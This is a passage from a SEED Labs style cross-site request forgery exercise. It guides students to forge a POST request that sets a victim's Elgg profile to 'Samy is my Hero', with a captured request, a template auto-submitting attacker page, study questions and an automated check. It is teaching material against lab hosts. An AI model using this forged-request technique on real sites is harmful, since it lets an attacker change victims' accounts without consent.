Next, Samy wants Alice's profile to say "Samy is my Hero", for everybody to see. Alice would never write that, so you forge the request that does. Samy can post Alice a message in Elgg with a link to his site, `www.attacker32.com`; when she opens it, his page launches the attack.

To change their profile, a user fills in the form on Elgg's profile page and submits it. That sends a POST request to the server-side script `/profile/edit.php`, which makes the change. `edit.php` accepts GET requests too, so Task 2's trick would work, but in this task you must forge a POST request, from Alice's browser, while she visits your page.

1. See what the request holds: edit your own profile as Samy with the Network tool open (Task 1), and look at the request. A GET request carries its parameters in the URL, but a POST request carries them in its message body. You may see something like this, with the parameters between the two ✰ symbols:

   ```
   http://www.seed-server.com/action/profile/edit

   POST /action/profile/edit HTTP/1.1
   Host: www.seed-server.com
   User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux i686; rv:23.0) ...
   Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
   Accept-Language: en-US,en;q=0.5
   Accept-Encoding: gzip, deflate
   Referer: http://www.seed-server.com/profile/elgguser1/edit
   Cookie: Elgg=p0dci8baqrl4i2ipv2mio3po05
   Connection: keep-alive
   Content-Type: application/x-www-form-urlencoded
   Content-Length: 642
   __elgg_token=fc98784a9fbd02b68682bbb0e75b428b&__elgg_ts=1403464813  ✰
   &name=elgguser1&description=%3Cp%3Iamelgguser1%3C%2Fp%3E
   &accesslevel%5Bdescription%5D=2&briefdescription= Iamelgguser1
   &accesslevel%5Bbriefdescription%5D=2&location=US
   ......                                                              ✰
   ```

2. Build your page from SEED's sample code below, which is `editprofile.html` in `~/lab/attacker`; the attacker's site serves it as `http://www.attacker32.com/editprofile.html`. The sample does not work as it is: change it to make your attack.

   ```html
   <html>
   <body>
   <h1>This page forges an HTTP POST request.</h1>
   <script type="text/javascript">

   function forge_post()
   {
       var fields;

       // The following are form entries need to be filled out by attackers.
       // The entries are made hidden, so the victim won't be able to see them.
       fields += "<input type='hidden' name='name' value='****'>";
       fields += "<input type='hidden' name='briefdescription' value='****'>";
       fields += "<input type='hidden' name='accesslevel[briefdescription]'
                                       value='2'>";                         // ①
       fields += "<input type='hidden' name='guid' value='****'>";

       // Create a <form> element.
       var p = document.createElement("form");

       // Construct the form
       p.action = "http://www.example.com";
       p.innerHTML = fields;
       p.method = "post";

       // Append the form to the current page.
       document.body.appendChild(p);

       // Submit the form
       p.submit();
   }


   // Invoke forge_post() after the page is loaded.
   window.onload = function() { forge_post();}
   </script>
   </body>
   </html>
   ```

   In Line ①, the value `2` makes a field's access level public. Without it, the access level is private by default, and others cannot see the field.

3. Try it as Alice: log in to Elgg as `alice`, then open your page.

> **Note:** In `~/lab/attacker/editprofile.html`, the sample code's Line ① is on one line.

> **Questions:**
>
> - **Question 1:** The forged request needs Alice's user id (guid). Boby targets Alice in particular, and needs her guid before the attack. He does not know her Elgg password, so he cannot log in as her to find it. How can he get it?
> - **Question 2:** Boby wants to attack anybody who visits his page, without knowing beforehand who they are. Can he still use CSRF to change the visitor's Elgg profile? Explain.

> **Differs from SEED:** SEED's handout uses the "HTTP Header Live" add-on to look at the request; this text names Firefox's Network tool instead.

> **Check:** the Check empties Alice's profile (every field, and her display name back to Alice) and puts a made-up text in her brief description, then logs in as Alice in a hidden tab of your Firefox and opens `http://www.attacker32.com/editprofile.html`. It passes when her brief description says "Samy is my Hero" afterwards (in any mix of capitals), where everybody can see it, changed from that visit. Do not use Elgg while it runs: if anyone else uses it meanwhile, the Check cannot tell what its visit did, and fails.
